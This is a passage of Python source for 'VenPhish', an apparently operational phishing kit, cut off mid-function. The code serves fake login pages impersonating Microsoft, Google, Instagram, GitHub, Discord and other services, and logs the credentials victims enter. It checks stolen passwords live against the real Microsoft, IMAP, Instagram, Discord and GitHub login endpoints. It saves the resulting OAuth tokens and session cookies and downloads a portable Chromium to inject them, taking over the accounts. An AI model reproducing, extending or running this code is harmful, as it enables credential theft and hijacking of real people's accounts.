#!/usr/bin/env python3

import base64
import http.cookiejar
import http.server
import imaplib
import json
import os
import platform
import queue
import re
import shutil
import signal
import socket
import socketserver
import sqlite3
import ssl
import stat
import struct
import subprocess
import sys
import tarfile
import tempfile
import threading
import time
import traceback
import urllib.error
import urllib.parse
import urllib.request
import zipfile
from datetime import datetime, timezone
from pathlib import Path

_NATIVE_ENCODING = (getattr(sys.stdout, "encoding", "") or "").lower()

if sys.stdout and hasattr(sys.stdout, "reconfigure"):
    try:
        sys.stdout.reconfigure(encoding="utf-8", errors="replace", line_buffering=True)
        sys.stderr.reconfigure(encoding="utf-8", errors="replace", line_buffering=True)
    except Exception:
        pass

VERSION       = "3.0"
DEFAULT_PORT  = 8080
BASE_DIR      = Path(__file__).resolve().parent
TEMPLATE_ROOT = BASE_DIR / "templates"
LOG_FILE      = BASE_DIR / "captures.log"
STATS_FILE    = BASE_DIR / "stats.json"
SESSIONS_FILE = BASE_DIR / "sessions.json"
VISITS_FILE   = BASE_DIR / "visits.json"
VISITS_LOG    = BASE_DIR / "visits.log"
BUNDLE_DIR    = BASE_DIR / "runtime"
VALIDATE_TIMEOUT = 10

def _enable_windows_vt():
    if os.name != "nt":
        return
    try:
        os.system("")
    except Exception:
        pass
    try:
        import ctypes
        k = ctypes.windll.kernel32
        for stream in (-11, -12):
            h = k.GetStdHandle(stream)
            mode = ctypes.c_ulong()
            if k.GetConsoleMode(h, ctypes.byref(mode)):
                k.SetConsoleMode(h, mode.value | 0x0004)
    except Exception:
        pass


_enable_windows_vt()


def supports_color():
    if os.environ.get("NO_COLOR") is not None:
        return 0
    if os.environ.get("CLICOLOR_FORCE", "").strip() not in ("", "0"):
        return 16777216
    try:
        if not sys.stdout.isatty():
            return 0
    except Exception:
        return 0
    term = os.environ.get("TERM", "").lower()
    if term in ("dumb", ""):
        if os.name != "nt":
            return 0
    if os.environ.get("COLORTERM", "").lower() in ("truecolor", "24bit"):
        return 16777216
    if os.environ.get("WT_SESSION") or os.environ.get("TERM_PROGRAM") in (
            "iTerm.app", "vscode", "WezTerm", "Hyper"):
        return 16777216
    if "256" in term or "truecolor" in term:
        return 256
    if term.startswith(("xterm", "screen", "tmux", "rxvt", "linux", "vt100", "ansi")):
        return 256 if os.environ.get("TERM_PROGRAM") else 16
    return 16 if term else 0


COLOR_DEPTH = supports_color()


def _c(rgb, c256, c16):
    if COLOR_DEPTH >= 16777216:
        return f"\033[38;2;{rgb[0]};{rgb[1]};{rgb[2]}m"
    if COLOR_DEPTH >= 256:
        return f"\033[38;5;{c256}m"
    if COLOR_DEPTH >= 16:
        return c16
    return ""


def _a(code):
    return code if COLOR_DEPTH else ""


RST  = _a("\033[0m")
BLD  = _a("\033[1m")
DIM  = _a("\033[2m")
ITA  = _a("\033[3m")
UND  = _a("\033[4m")

NEON_CYN   = _c((  0, 232, 255),  51, "\033[96m")
NEON_BLU   = _c(( 64, 156, 255),  39, "\033[94m")
NEON_PUR   = _c((150, 110, 255), 141, "\033[95m")
NEON_MAG   = _c((255,  64, 214), 201, "\033[95m")
NEON_PINK  = _c((255,  86, 162), 198, "\033[95m")
NEON_RED   = _c((255,  61,  87), 203, "\033[91m")
NEON_ORG   = _c((255, 138,  48), 208, "\033[93m")
NEON_AMBER = _c((255, 185,  40), 214, "\033[93m")
NEON_YEL   = _c((255, 232,  86), 227, "\033[93m")
NEON_GRN   = _c((  0, 255, 156),  48, "\033[92m")
NEON_LIME  = _c((166, 255,  97), 155, "\033[92m")
DEEP_RED   = _c(( 92,  70, 180),  60, "\033[34m")
DIM_GRY    = _c((110, 118, 140), 243, "\033[90m")
DIM_WHT    = _c((186, 196, 214), 252, "\033[37m")

RED, DRD = NEON_RED, DEEP_RED
GRN, YEL = NEON_GRN, NEON_YEL
BLU, MAG = NEON_BLU, NEON_MAG
CYN, GRY = NEON_CYN, DIM_GRY
WHT  = _c((238, 244, 255), 255, "\033[97m")

GRAD = [NEON_CYN, NEON_BLU, NEON_PUR, NEON_MAG, NEON_PINK, NEON_RED]


def _supports_unicode():
    if os.environ.get("VENPHISH_ASCII"):
        return False
    enc = _NATIVE_ENCODING or (getattr(sys.stdout, "encoding", "") or "").lower()
    if "utf" not in enc.replace("-", ""):
        return False
    if os.name == "nt" and not (os.environ.get("WT_SESSION")
                                or os.environ.get("TERM_PROGRAM")):
        return False
    try:
        "▸✓★◆═│".encode(enc or "utf-8")
        return True
    except Exception:
        return False


UNI = _supports_unicode()

if UNI:
    G_ARROW, G_OK, G_BAD, G_WARN = "▸", "✓", "✗", "!"
    G_STAR, G_DIAMOND, G_DOT     = "★", "◆", "●"
    G_TL, G_TR, G_BL, G_BR       = "┌", "┐", "└", "┘"
    G_H,  G_V,  G_TEE_L, G_TEE_R = "─", "│", "├", "┤"
    G_RTL, G_RTR, G_RBL, G_RBR   = "╭", "╮", "╰", "╯"
    G_HEAVY = "═"
    G_LEAD, G_TRAIL = "▸▸▸", "◂◂◂"
    G_BAR_FULL, G_BAR_EMPTY = "█", "░"
    G_SHADE = "░▒▓"
    SPINNER = ["⣾", "⣷", "⣯", "⣟", "⡿", "⢿", "⣻", "⣽"]
else:
    G_ARROW, G_OK, G_BAD, G_WARN = ">", "+", "x", "!"
    G_STAR, G_DIAMOND, G_DOT     = "*", "*", "o"
    G_TL, G_TR, G_BL, G_BR       = "+", "+", "+", "+"
    G_H,  G_V,  G_TEE_L, G_TEE_R = "-", "|", "+", "+"
    G_RTL, G_RTR, G_RBL, G_RBR   = "+", "+", "+", "+"
    G_HEAVY = "="
    G_LEAD, G_TRAIL = ">>>", "<<<"
    G_BAR_FULL, G_BAR_EMPTY = "#", "."
    G_SHADE = ":::"
    SPINNER = ["|", "/", "-", "\\"]


UI_MIN_W, UI_MAX_W = 56, 96


def ui_width():
    try:
        cols = shutil.get_terminal_size(fallback=(80, 24)).columns
    except Exception:
        cols = 80
    return max(UI_MIN_W, min(UI_MAX_W, cols - 4))


def vis_len(s):
    return len(re.sub(r"\x1b\[[0-9;]*m", "", s))


def rule(width=None, char=None):
    return (char or G_H) * (width if width is not None else ui_width())


def panel_top(title, width=None, col=None):
    w = width if width is not None else ui_width()
    col = col or NEON_CYN
    label = f" {title} "
    fill = max(0, w - vis_len(label) - 1)
    return (f"  {DEEP_RED}{G_TL}{G_H}{RST}{col}{BLD}{label}{RST}"
            f"{DEEP_RED}{G_H * fill}{G_TR}{RST}")


def panel_bottom(width=None):
    w = width if width is not None else ui_width()
    return f"  {DEEP_RED}{G_BL}{G_H * w}{G_BR}{RST}"


def panel_sep(width=None):
    w = width if width is not None else ui_width()
    return f"  {DEEP_RED}{G_TEE_L}{G_H * w}{G_TEE_R}{RST}"


def panel_row(content, width=None):
    w = width if width is not None else ui_width()
    pad = " " * max(0, w - vis_len(content))
    return f"  {DEEP_RED}{G_V}{RST}{content}{pad}{DEEP_RED}{G_V}{RST}"


def section(title, width=None, col=None):
    w = width if width is not None else ui_width()
    col = col or NEON_CYN
    head = f"  {DEEP_RED}{G_H * 3} {col}{BLD}{title}{RST} "
    fill = max(0, w - vis_len(title) - 6)
    return head + f"{DEEP_RED}{G_H * fill}{RST}"


def progress_bar(done, total, width=28):
    try:
        frac = 0.0 if not total else max(0.0, min(1.0, done / float(total)))
    except Exception:
        frac = 0.0
    filled = int(round(frac * width))
    bar = G_BAR_FULL * filled + G_BAR_EMPTY * (width - filled)
    return f"{NEON_CYN}{bar}{RST} {NEON_YEL}{BLD}{frac * 100:5.1f}%{RST}"


def human_bytes(n):
    try:
        n = float(n)
    except Exception:
        return "?"
    for unit in ("B", "KB", "MB", "GB"):
        if n < 1024 or unit == "GB":
            return f"{n:.0f}{unit}" if unit == "B" else f"{n:.1f}{unit}"
        n /= 1024
    return f"{n:.1f}GB"

_lock        = threading.Lock()
_cap_count   = 0
_valid_cnt   = 0
_invalid_cnt = 0
_session_cnt = 0
_sessions    = {}
_vcache      = {}
_VCACHE_TTL  = 60
_RUN_TOKEN   = base64.urlsafe_b64encode(os.urandom(12)).decode().rstrip("=")
_HEALTH_PATH = f"/__vp/{_RUN_TOKEN}"

_visits      = []
_visit_cnt   = 0
_visit_seen  = {}
VISIT_DEDUPE = 900
GEO_LOOKUP   = True

_inject_q    = queue.Queue()
AUTO_INJECT  = "ask"

def detect_platform():
    if os.environ.get("TERMUX_VERSION") or os.path.isdir("/data/data/com.termux"):
        return "termux"
    s = platform.system().lower()
    return {"linux": "linux", "darwin": "macos", "windows": "windows"}.get(s, s)

def detect_arch():
    m = platform.machine().lower()
    if m in ("x86_64", "amd64"):  return "amd64"
    if m in ("aarch64", "arm64"): return "arm64"
    if m.startswith("armv7") or m.startswith("armhf"): return "arm"
    return m

PLATFORM = detect_platform()
ARCH     = detect_arch()

IS_WINDOWS = PLATFORM == "windows"
IS_TERMUX  = PLATFORM == "termux"
EXE        = ".exe" if IS_WINDOWS else ""
TERMUX_PREFIX = os.environ.get("PREFIX", "/data/data/com.termux/files/usr")


def kill_tree(proc):
    if proc is None:
        return
    try:
        if IS_WINDOWS:
            subprocess.run(["taskkill", "/F", "/T", "/PID", str(proc.pid)],
                           capture_output=True)
        else:
            pgid = os.getpgid(proc.pid)
            if pgid <= 1 or pgid != proc.pid or pgid == os.getpgid(0):
                raise ProcessLookupError(f"refusing killpg on group {pgid}")
            os.killpg(pgid, signal.SIGKILL)
    except Exception:
        try: proc.kill()
        except Exception: pass
    try: proc.wait(timeout=5)
    except Exception: pass


def _which(name):
    found = shutil.which(name)
    if found:
        return found
    if IS_TERMUX:
        cand = os.path.join(TERMUX_PREFIX, "bin", name)
        if os.path.exists(cand):
            return cand
    return None


def _dir_size(path):
    total = 0
    try:
        for root, _, files in os.walk(path):
            for f in files:
                try: total += os.path.getsize(os.path.join(root, f))
                except OSError: pass
    except OSError:
        pass
    return total


def _human(n):
    n = float(n)
    for unit in ("B", "KB", "MB", "GB"):
        if n < 1024 or unit == "GB":
            return f"{n:.0f}{unit}" if unit == "B" else f"{n:.1f}{unit}"
        n /= 1024.0
    return f"{n:.1f}GB"


def _download(url, dest, label="file", min_bytes=0, progress=True):
    dest = Path(dest)
    dest.parent.mkdir(parents=True, exist_ok=True)
    part = dest.with_name(dest.name + ".part")
    req = urllib.request.Request(url, headers={"User-Agent": f"VenPhish/{VERSION}"})
    got = 0
    try:
        with urllib.request.urlopen(req, timeout=120) as resp:
            declared = resp.headers.get("Content-Length")
            total = int(declared) if declared else 0
            last = 0.0
            with open(part, "wb") as f:
                while True:
                    chunk = resp.read(262144)
                    if not chunk:
                        break
                    f.write(chunk)
                    got += len(chunk)
                    now = time.time()
                    if progress and (now - last > 0.2):
                        last = now
                        if total:
                            pct = got * 100.0 / total
                            bar = int(pct // 4)
                            sys.stdout.write(
                                f"\r    {DIM_WHT}{label}{RST} "
                                f"{NEON_CYN}[{'█'*bar}{'░'*(25-bar)}]{RST} "
                                f"{NEON_YEL}{pct:5.1f}%{RST} "
                                f"{DIM_GRY}{_human(got)}/{_human(total)}{RST}  ")
                        else:
                            sys.stdout.write(
                                f"\r    {DIM_WHT}{label}{RST} "
                                f"{DIM_GRY}{_human(got)}{RST}  ")
                        sys.stdout.flush()
        if progress:
            sys.stdout.write("\r" + " " * 78 + "\r")
            sys.stdout.flush()
        if total and got != total:
            raise OSError(f"truncated: got {got} of {total} bytes")
        if min_bytes and got < min_bytes:
            raise OSError(f"implausibly small download ({got} bytes)")
        part.replace(dest)
        return dest
    except Exception:
        try: part.unlink(missing_ok=True)
        except Exception: pass
        raise


CFT_ENDPOINT = ("https://googlechromelabs.github.io/chrome-for-testing/"
                "last-known-good-versions-with-downloads.json")

CFT_PLATFORMS = {
    ("linux",   "amd64"): "linux64",
    ("linux",   "arm64"): "linux-arm64",
    ("windows", "amd64"): "win64",
    ("windows", "arm64"): "win64",
    ("windows", "arm"):   "win32",
    ("macos",   "amd64"): "mac-x64",
    ("macos",   "arm64"): "mac-arm64",
}

CHROMIUM_DIR = BUNDLE_DIR / "chromium"


def _bundled_chrome_binary(cft=None):
    if cft is None:
        cft = CFT_PLATFORMS.get((PLATFORM, ARCH))
        if cft is None:
            return None
    if not CHROMIUM_DIR.is_dir():
        return None
    names = ("chrome.exe",) if IS_WINDOWS else (
        "chrome", "Google Chrome for Testing", "Chromium")
    for root, _, files in os.walk(CHROMIUM_DIR):
        if cft and f"chrome-{cft}" not in root.replace("\\", "/"):
            continue
        for n in names:
            if n in files:
                p = os.path.join(root, n)
                if IS_WINDOWS or os.access(p, os.X_OK):
                    return p
    return None


def _browser_runs(path):
    try:
        r = subprocess.run([path, "--version"], capture_output=True,
                           timeout=20, text=True)
        return r.returncode == 0
    except Exception:
        return False


def ensure_portable_browser(quiet=False):
    cft = CFT_PLATFORMS.get((PLATFORM, ARCH))
    if not cft:
        if not quiet:
            if IS_TERMUX:
                err("Termux/Android has no Chrome for Testing build, "
                    "session inject needs a desktop OS. Captures still work.")
            else:
                err(f"No portable browser build for {PLATFORM}/{ARCH}")
        return None

    existing = _bundled_chrome_binary(cft)
    if existing and _browser_runs(existing):
        return existing

    if not quiet:
        info(f"Fetching portable Chromium for {PLATFORM}/{ARCH} ({cft})...")
    try:
        req = urllib.request.Request(CFT_ENDPOINT,
                                     headers={"User-Agent": f"VenPhish/{VERSION}"})
        with urllib.request.urlopen(req, timeout=30) as r:
            meta = json.loads(r.read().decode("utf-8", "replace"))
        stable = meta["channels"]["Stable"]
        version = stable.get("version", "?")
        url = next((e["url"] for e in stable["downloads"]["chrome"]
                    if e.get("platform") == cft), None)
        if not url:
            err(f"Chrome for Testing has no '{cft}' build listed")
            return None
    except Exception as e:
        err(f"Could not read Chrome for Testing index: {type(e).__name__}")
        return None

    BUNDLE_DIR.mkdir(parents=True, exist_ok=True)
    archive = BUNDLE_DIR / f"chrome-{cft}.zip"
    staging = CHROMIUM_DIR.with_name(CHROMIUM_DIR.name + ".tmp")
    try:
        if not quiet:
            info(f"Chromium {version}, about 150 MB, one time only")
        _download(url, archive, label=f"chromium {version}",
                  min_bytes=20_000_000, progress=not quiet)

        shutil.rmtree(staging, ignore_errors=True)
        staging.mkdir(parents=True, exist_ok=True)
        with zipfile.ZipFile(archive) as zf:
            zf.extractall(staging)

        shutil.rmtree(CHROMIUM_DIR, ignore_errors=True)
        staging.replace(CHROMIUM_DIR)
        archive.unlink(missing_ok=True)

        if not IS_WINDOWS:
            for root, _, files in os.walk(CHROMIUM_DIR):
                for f in files:
                    if "." in f and not f.endswith((".so", ".sh")) and ".so." not in f:
                        continue
                    p = os.path.join(root, f)
                    try:
                        os.chmod(p, os.stat(p).st_mode | stat.S_IEXEC |
                                 stat.S_IXGRP | stat.S_IXOTH)
                    except OSError:
                        pass

        binary = _bundled_chrome_binary()
        if not binary:
            err("extracted archive contained no chrome binary")
            return None
        if not quiet:
            ok(f"portable Chromium {version} ready")
        return binary
    except Exception as e:
        shutil.rmtree(staging, ignore_errors=True)
        try: archive.unlink(missing_ok=True)
        except Exception: pass
        err(f"portable browser install failed: {type(e).__name__}: {e}")
        return None


CF_URLS = {
    ("linux",   "amd64"): "https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-amd64",
    ("linux",   "arm64"): "https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-arm64",
    ("linux",   "arm"):   "https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-arm",
    ("termux",  "arm64"): "https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-arm64",
    ("termux",  "amd64"): "https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-amd64",
    ("termux",  "arm"):   "https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-arm",
    ("windows", "amd64"): "https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-windows-amd64.exe",
    ("macos",   "amd64"): "https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-darwin-amd64.tgz",
    ("macos",   "arm64"): "https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-darwin-amd64.tgz",
}

def get_cloudflared_path():
    found = _which("cloudflared")
    if found:
        return found
    for cand in (BASE_DIR / f"cloudflared{EXE}", BUNDLE_DIR / f"cloudflared{EXE}"):
        if cand.exists():
            return str(cand)
    return None

def install_cloudflared():
    if IS_TERMUX and _which("pkg"):
        info("Attempting pkg install cloudflared...")
        try:
            r = subprocess.run(["pkg", "install", "-y", "cloudflared"],
                               capture_output=True, text=True, timeout=300)
            if r.returncode == 0 and _which("cloudflared"):
                ok("cloudflared installed via pkg")
                return _which("cloudflared")
        except Exception:
            pass

    url = CF_URLS.get((PLATFORM, ARCH))
    if not url:
        for (p, _), u in CF_URLS.items():
            if p == PLATFORM:
                url = u; break
    if not url:
        err(f"No cloudflared build for {PLATFORM}/{ARCH}. Install it manually "
            f"and make sure it is on PATH")
        return None

    dest = BUNDLE_DIR / f"cloudflared{EXE}"

    info(f"Downloading cloudflared for {PLATFORM}/{ARCH}...")
    try:
        if url.endswith(".tgz"):
            tmp = BUNDLE_DIR / "cloudflared.tgz"
            _download(url, tmp, label="cloudflared", min_bytes=1_000_000)
            payload = None
            with tarfile.open(tmp, mode="r:gz") as tf:
                for m in tf.getmembers():
                    if "cloudflared" in m.name and m.isfile():
                        ef = tf.extractfile(m)
                        if ef:
                            payload = ef.read(); break
            tmp.unlink(missing_ok=True)
            if payload is None:
                raise OSError("no cloudflared binary inside archive")
            dest.write_bytes(payload)
        else:
            _download(url, dest, label="cloudflared", min_bytes=1_000_000)

        if not IS_WINDOWS:
            dest.chmod(dest.stat().st_mode | stat.S_IEXEC | stat.S_IXGRP | stat.S_IXOTH)
        ok("cloudflared installed")
        return str(dest)
    except Exception as e:
        try: dest.unlink(missing_ok=True)
        except Exception: pass
        err(f"Download failed: {type(e).__name__}: {e}")
        return None

def ensure_cloudflared():
    return get_cloudflared_path() or install_cloudflared()

def _ua():
    return ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/120.0 Safari/537.36")

def cookie_host(domain):
    d = (domain or "").strip()
    if not d:
        return d
    if d.startswith("."):
        d = d[1:]
    bare = d.strip("[]")
    try:
        import ipaddress
        ipaddress.ip_address(bare)
        return bare
    except ValueError:
        pass
    if "." not in d:
        return d
    return "." + d


def cookiejar_to_list(jar, domain_filter=""):
    out = []
    for c in jar:
        if domain_filter and domain_filter not in c.domain:
            continue
        httponly = False
        try:
            httponly = bool(c._rest.get("HttpOnly", False) or c._rest.get("httponly", False))
        except Exception:
            pass
        out.append({
            "name":     c.name,
            "value":    c.value,
            "domain":   cookie_host(c.domain),
            "path":     c.path or "/",
            "secure":   bool(c.secure),
            "httpOnly": httponly,
            "expires":  int(c.expires) if c.expires else 0,
        })
    return out


def auth_microsoft(username, password):
    data = urllib.parse.urlencode({
        "client_id":  "4765445b-32c6-49b0-83e6-1d93765276ca",
        "grant_type": "password",
        "username":   username,
        "password":   password,
        "scope":      "openid profile offline_access",
    }).encode()
    req = urllib.request.Request(
        "https://login.microsoftonline.com/common/oauth2/v2.0/token",
        data=data,
        headers={"Content-Type": "application/x-www-form-urlencoded",
                 "User-Agent": _ua()},
    )
    try:
        resp = urllib.request.urlopen(req, timeout=VALIDATE_TIMEOUT)
        body = json.loads(resp.read().decode("utf-8", errors="replace"))
        session = {
            "kind": "oauth",
            "data": {
                "access_token":  body.get("access_token"),
                "refresh_token": body.get("refresh_token"),
                "id_token":      body.get("id_token"),
                "expires_in":    body.get("expires_in"),
            },
            "url":  "https://portal.office.com",
            "note": "OAuth tokens, use with Graph API / az CLI",
        }
        return "valid", "token issued", session
    except urllib.error.HTTPError as e:
        try: body = e.read().decode("utf-8", errors="replace")
        except Exception: body = ""
        for code, note in [
            ("AADSTS50076", "MFA required"),
            ("AADSTS50158", "conditional access"),
            ("AADSTS70008", "expired consent"),
            ("AADSTS50053", "account locked"),
            ("AADSTS50055", "expired password"),
            ("AADSTS50057", "account disabled"),
            ("AADSTS65001", "admin consent needed"),
            ("AADSTS50072", "additional auth required"),
            ("AADSTS50074", "strong auth required"),
            ("AADSTS50097", "device auth required"),
        ]:
            if code in body: return "valid", note, None
        for code, note in [
            ("AADSTS50126", "wrong password"),
            ("AADSTS50034", "user not found"),
            ("AADSTS50059", "no tenant"),
            ("AADSTS50128", "invalid tenant"),
            ("AADSTS90002", "tenant not found"),
            ("AADSTS65004", "consent denied"),
        ]:
            if code in body: return "invalid", note, None
        return "unverified", "unknown response", None
    except Exception as e:
        return "unverified", type(e).__name__, None


def auth_imap(server, port, username, password):
    try:
        ctx = ssl.create_default_context()
        m = imaplib.IMAP4_SSL(server, port, ssl_context=ctx, timeout=VALIDATE_TIMEOUT)
        m.login(username, password)
        m.logout()
        return "valid", f"IMAP {server} OK", None
    except imaplib.IMAP4.error as e:
        msg = str(e).lower()
        if "application-specific password" in msg or "application specific" in msg:
            return "valid", "2FA on, app password needed", None
        if "authenticationfailed" in msg or "invalid credentials" in msg or "login failed" in msg:
            return "invalid", "IMAP auth failed", None
        if "web login required" in msg:
            return "unverified", "web login required", None
        return "unverified", f"IMAP error: {type(e).__name__}", None
    except (socket.timeout, OSError) as e:
        return "unverified", f"IMAP unreachable: {type(e).__name__}", None
    except Exception as e:
        return "unverified", f"IMAP error: {type(e).__name__}", None

def auth_yahoo(u, p):   return auth_imap("imap.mail.yahoo.com", 993, u, p)
def auth_outlook(u, p): return auth_imap("outlook.office365.com", 993, u, p)
def auth_gmail(u, p):   return auth_imap("imap.gmail.com", 993, u, p)


def auth_instagram(username, password):
    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    opener.addheaders = [
        ("User-Agent", _ua()),
        ("Accept", "*/*"),
        ("Accept-Language", "en-US,en;q=0.9"),
    ]
    try:
        opener.open("https://www.instagram.com/accounts/login/", timeout=VALIDATE_TIMEOUT)
        csrf = next((c.value for c in jar if c.name == "csrftoken"), None)
        if not csrf:
            return "unverified", "no CSRF token", None
        enc = f"#PWD_INSTAGRAM_BROWSER:0:{int(time.time())}:{password}"
        payload = urllib.parse.urlencode({"username": username, "enc_password": enc}).encode()
        req = urllib.request.Request(
            "https://www.instagram.com/accounts/login/ajax/",
            data=payload,
            headers={
                "Content-Type":      "application/x-www-form-urlencoded",
                "X-CSRFToken":       csrf,
                "X-Instagram-AJAX":  "1",
                "X-Requested-With":  "XMLHttpRequest",
                "Referer":           "https://www.instagram.com/accounts/login/",
                "User-Agent":        _ua(),
            },
        )
        resp = opener.open(req, timeout=VALIDATE_TIMEOUT)
        body = json.loads(resp.read().decode("utf-8", errors="replace"))
        if body.get("authenticated"):
            cookies = cookiejar_to_list(jar, "instagram.com")
            if cookies:
                session = {
                    "kind": "cookies",
                    "data": cookies,
                    "url":  "https://www.instagram.com/",
                    "note": f"{len(cookies)} cookies, browser inject supported",
                }
                return "valid", "authenticated", session
            return "valid", "authenticated (no cookies)", None
        if body.get("message") == "checkpoint_required":
            return "valid", "checkpoint required", None
        if body.get("two_factor_required"):
            return "valid", "2FA required", None
        if body.get("user") is False:
            return "invalid", "user not found", None
        if body.get("authenticated") is False:
            return "invalid", "wrong password", None
        return "unverified", "unexpected response shape", None
    except Exception as e:
        return "unverified", type(e).__name__, None


def auth_discord(username, password):
    try:
        payload = json.dumps({"login": username, "password": password}).encode()
        req = urllib.request.Request(
            "https://discord.com/api/v9/auth/login",
            data=payload,
            headers={
                "Content-Type":     "application/json",
                "User-Agent":       _ua(),
                "Accept":           "application/json",
                "X-Discord-Locale": "en-US",
            },
        )
        resp = urllib.request.urlopen(req, timeout=VALIDATE_TIMEOUT)
        body = json.loads(resp.read().decode("utf-8", errors="replace"))
        token = body.get("token")
        if token:
            session = {
                "kind": "token",
                "data": {"token": token, "localstorage_key": "token"},
                "url":  "https://discord.com/app",
                "note": "Discord token, browser inject supported",
            }
            return "valid", "token issued", session
        if body.get("mfa") or body.get("totp"):
            return "valid", "2FA required", None
        if body.get("captcha_key"):
            return "unverified", "captcha required", None
        return "invalid", "login rejected", None
    except urllib.error.HTTPError as e:
        try: body = json.loads(e.read().decode("utf-8", errors="replace"))
        except Exception: body = {}
        if body.get("code") == 50035 or body.get("errors"):
            return "invalid", "credentials invalid", None
        if body.get("captcha_key") or e.code == 400:
            return "unverified", "captcha gate", None
        return "unverified", f"HTTP {e.code}", None
    except Exception as e:
        return "unverified", type(e).__name__, None


def auth_github(username, password):
    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    opener.addheaders = [("User-Agent", _ua()), ("Accept", "text/html,application/xhtml+xml")]
    try:
        resp = opener.open("https://github.com/login", timeout=VALIDATE_TIMEOUT)
        html = resp.read().decode("utf-8", errors="replace")
        tok_m   = re.search(r'name="authenticity_token"\s+value="([^"]+)"', html)
        ts_m    = re.search(r'name="timestamp"\s+value="([^"]+)"', html)
        tss_m   = re.search(r'name="timestamp_secret"\s+value="([^"]+)"', html)
        if not tok_m:
            return "unverified", "no CSRF", None
        payload = urllib.parse.urlencode({
            "authenticity_token": tok_m.group(1),
            "login":              username,
            "password":           password,
            "trusted_device":     "",
            "webauthn-support":   "supported",
            "webauthn-iuvpaa-support": "unsupported",
            "return_to":          "https://github.com/login",
            "allow_signup":       "",
            "client_id":          "",
            "integration":        "",
            "required_field_abcd": "",
            "timestamp":          ts_m.group(1) if ts_m else "",
            "timestamp_secret":   tss_m.group(1) if tss_m else "",
        }).encode()
        req = urllib.request.Request(
            "https://github.com/session",
            data=payload,
            headers={
                "Content-Type":     "application/x-www-form-urlencoded",
                "Referer":          "https://github.com/login",
                "Origin":           "https://github.com",
                "User-Agent":       _ua(),
            },
        )
        try:
            resp = opener.open(req, timeout=VALIDATE_TIMEOUT)
            final_url  = resp.url
            final_html = resp.read().decode("utf-8", errors="replace")
        except urllib.error.HTTPError as e:
            final_url  = getattr(e, "url", "")
            final_html = e.read().decode("utf-8", errors="replace")

        if "Incorrect username or password" in final_html:
            return "invalid", "wrong credentials", None
        if "two-factor" in final_url.lower() or "/sessions/two-factor" in final_url:
            return "valid", "2FA required", None
        has_user_session = any(c.name == "user_session" for c in jar)
        if has_user_session:
            cookies = cookiejar_to_list(jar, "github.com")
            session = {
                "kind": "cookies",
                "data": cookies,
                "url":  "https://github.com/",
                "note": f"{len(cookies)} cookies, browser inject supported",
            }
            return "valid", "web session", session
        return "unverified", "no session cookie", None
    except Exception as e:
        return "unverified", type(e).__name__, None


TEMPLATES = {
    "microsoft": {"display": "MICROSOFT",  "desc": "Microsoft 365 / Outlook",       "redirect": "https://login.microsoftonline.com",     "auth": auth_microsoft, "inject": "oauth"},
    "google":    {"display": "GOOGLE",     "desc": "Google / Gmail",                "redirect": "https://accounts.google.com",           "auth": auth_gmail,     "inject": None},
    "instagram": {"display": "INSTAGRAM",  "desc": "Instagram",                     "redirect": "https://www.instagram.com/",            "auth": auth_instagram, "inject": "browser"},
    "facebook":  {"display": "FACEBOOK",   "desc": "Facebook / Meta",               "redirect": "https://www.facebook.com/",             "auth": None,           "inject": None},
    "linkedin":  {"display": "LINKEDIN",   "desc": "LinkedIn Professional Network", "redirect": "https://www.linkedin.com/login",        "auth": None,           "inject": None},
    "github":    {"display": "GITHUB",     "desc": "GitHub Account",                "redirect": "https://github.com/login",              "auth": auth_github,    "inject": "browser"},
    "netflix":   {"display": "NETFLIX",    "desc": "Netflix Streaming",             "redirect": "https://www.netflix.com/login",         "auth": None,           "inject": None},
    "twitter":   {"display": "TWITTER",    "desc": "X / Twitter",                   "redirect": "https://x.com/i/flow/login",            "auth": None,           "inject": None},
    "apple":     {"display": "APPLE",      "desc": "Apple ID / iCloud",             "redirect": "https://appleid.apple.com",             "auth": None,           "inject": None},
    "yahoo":     {"display": "YAHOO",      "desc": "Yahoo Mail",                    "redirect": "https://login.yahoo.com",               "auth": auth_yahoo,     "inject": None},
    "discord":   {"display": "DISCORD",    "desc": "Discord",                       "redirect": "https://discord.com/login",             "auth": auth_discord,   "inject": "browser"},
    "amazon":    {"display": "AMAZON",     "desc": "Amazon",                        "redirect": "https://www.amazon.com/ap/signin",      "auth": None,           "inject": None},
}

def available_templates():
    return [k for k in TEMPLATES if (TEMPLATE_ROOT / k / "index.html").is_file()]


def authenticate(template, username, password):
    meta = TEMPLATES.get(template, {})
    fn = meta.get("auth")
    if not fn or not username or not password:
        return "unvalidated", "no validator", None
    key = (template, username.lower(), password)
    now = time.time()
    with _lock:
        cached = _vcache.get(key)
        if cached and now - cached[1] < _VCACHE_TTL:
            return cached[0]
    try:
        result = fn(username, password)
    except Exception as e:
        result = ("unverified", f"auth error: {type(e).__name__}", None)
    with _lock:
        if len(_vcache) > 256:
            for k in [k for k, v in _vcache.items() if now - v[1] >= _VCACHE_TTL]:
                _vcache.pop(k, None)
            if len(_vcache) > 256:
                for k in sorted(_vcache, key=lambda k: _vcache[k][1])[:len(_vcache) - 256]:
                    _vcache.pop(k, None)
        _vcache[key] = (result, now)
    return result


def save_session(cap_id, template, session):
    global _session_cnt
    if not session:
        return False
    with _lock:
        _sessions[str(cap_id)] = {
            "cap_id":    cap_id,
            "template":  template,
            "kind":      session.get("kind", ""),
            "data":      session.get("data"),
            "url":       session.get("url", ""),
            "note":      session.get("note", ""),
            "captured":  datetime.now(timezone.utc).isoformat(),
        }
        _session_cnt += 1
        snapshot = json.dumps(_sessions, indent=2)
    try:
        tmp = SESSIONS_FILE.with_suffix(".json.tmp")
        tmp.write_text(snapshot, encoding="utf-8")
        tmp.replace(SESSIONS_FILE)
    except Exception:
        pass
    return True


def load_sessions():
    global _sessions, _session_cnt
    if not SESSIONS_FILE.exists():
        return
    try:
